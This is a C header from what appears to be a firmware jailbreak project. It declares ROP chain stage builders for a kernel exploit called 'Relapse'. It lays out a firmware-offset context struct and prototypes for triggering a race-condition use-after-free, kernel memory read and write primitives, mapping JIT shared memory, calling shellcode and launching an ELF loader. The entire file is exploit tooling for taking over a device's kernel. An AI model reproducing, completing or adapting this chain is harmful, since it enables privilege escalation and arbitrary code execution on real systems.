/* Relapse ROP stage builders — port of chains/relapse_stages.py
 * (RelapseStageMixin). Each stage builds one self-contained chain with bp_rop
 * and returns pointer+len via bp_rop_build(r, 0, &len). The orchestrator state
 * the Python mixin reads from `self` is passed explicitly as bp_sctx. */
#pragma once
#include "bp_rop.h"
#include "bp_offsets.h"

typedef struct {
    const bp_fw_t     *f;
    uint64_t           N, LC, LK_base, kbase;
    uint64_t           SCRATCH, CONN_FD_LOC;
    uint64_t           cur_dest;     /* _cur_dest(); _new_rop base = cur_dest+0x50 */
    uint64_t           reload_dest;  /* _reload_dest() (the other chain slot) */
    uint64_t           reload_size;  /* RELOAD_SIZE */
    const bp_relapse_t *ro;
    const bp_tune_t    *tune;
    const char         *fw_str;      /* for stage_done's fw != "13.20" check */
} bp_sctx;

/* Fill sctx from a bound firmware + runtime bases, using relapse.py's layout:
 *   BUF=N+buf_recv, CONN_FD=BUF+0x1000, SCRATCH=BUF+0x2000,
 *   CHAIN_A=N+buf_recv+0x7E90, CHAIN_B=N+buf_recv+0x41E90, RELOAD_SIZE=0xC000.
 * next_b selects which chain slot is current (orchestrator starts on B). */
int bp_sctx_init(bp_sctx *c, const bp_fw_t *f, uint64_t N, uint64_t LC,
                 uint64_t LK_base, uint64_t kbase, int next_b);

/* Each stage: fills a fresh bp_rop (caller frees it) and returns the built
 * chain bytes; *len gets the length. `r` must be uninitialized on entry. */
typedef const uint8_t *bp_chain;
#define STAGE(name, ...) bp_chain bp_stage_##name(bp_sctx *c, bp_rop *r, ##__VA_ARGS__, size_t *len)

STAGE(relocate_workarea, uint64_t size);
STAGE(copy_conn_fd, uint64_t new_fd_loc);
STAGE(aio_cleanup, const uint8_t *ids_data, int count);
STAGE(close_fds, const int32_t *fds, int n);
STAGE(get_affinity);
STAGE(park_workers, int batch_idx, int n_per_batch);
STAGE(setup_batch, int batch_idx, int n_per_batch);
STAGE(race_load, const uint8_t *group_ids_data, int group_count,
      uint64_t target1_rva, uint64_t target2_rva);
STAGE(race_fire, int group_count, int uaf_only);
STAGE(name_to_mib, const char *name);
STAGE(write_test, const char *name, uint32_t test_value);
STAGE(cancel_read, const uint8_t *group_ids_data, int cancel_index, const char *name);
STAGE(cancel_and_test, const uint8_t *group_ids_data, int cancel_index,
      const char *name, uint32_t test_value);
STAGE(kread_batch, const uint64_t *addrs, int n);
STAGE(kwrite32, uint64_t addr, uint32_t value);
STAGE(kwrite32_batch, const uint64_t *addrs, const uint32_t *values, int n);
STAGE(kwrite32_oidc, uint32_t value);
STAGE(jitshm_create, uint64_t size);
STAGE(mmap_fd, uint64_t size, int fd, int prot, int flags);
STAGE(recv_into, uint64_t dest_addr, uint64_t size);
STAGE(socket_ipv6_pair);
STAGE(setsockopt_ipv6, int fd0, int fd1);
STAGE(create_single_pipe);
STAGE(call_elfldr, uint64_t entry, uint32_t rw0, uint32_t rw1, uint32_t rwpipe0,
      uint32_t rwpipe1, uint64_t pipe_f_data, uint64_t kernel_data_base,
      uint64_t dlsym_addr);
STAGE(call_shellcode, uint64_t entry, uint64_t args_addr, uint64_t result_offset,
      uint64_t result_size, uint64_t stack_top);
STAGE(kexp_spawn, uint64_t entry, uint32_t master_rd, uint32_t master_wr,
      uint32_t victim_rd, uint32_t victim_wr, uint64_t allproc_addr,
      uint64_t elfldr_addr, uint64_t elfldr_size);
STAGE(kexp_join, uint64_t pthread_handle);
STAGE(done, const char *msg, int halt);
STAGE(diag, const char *test_name);
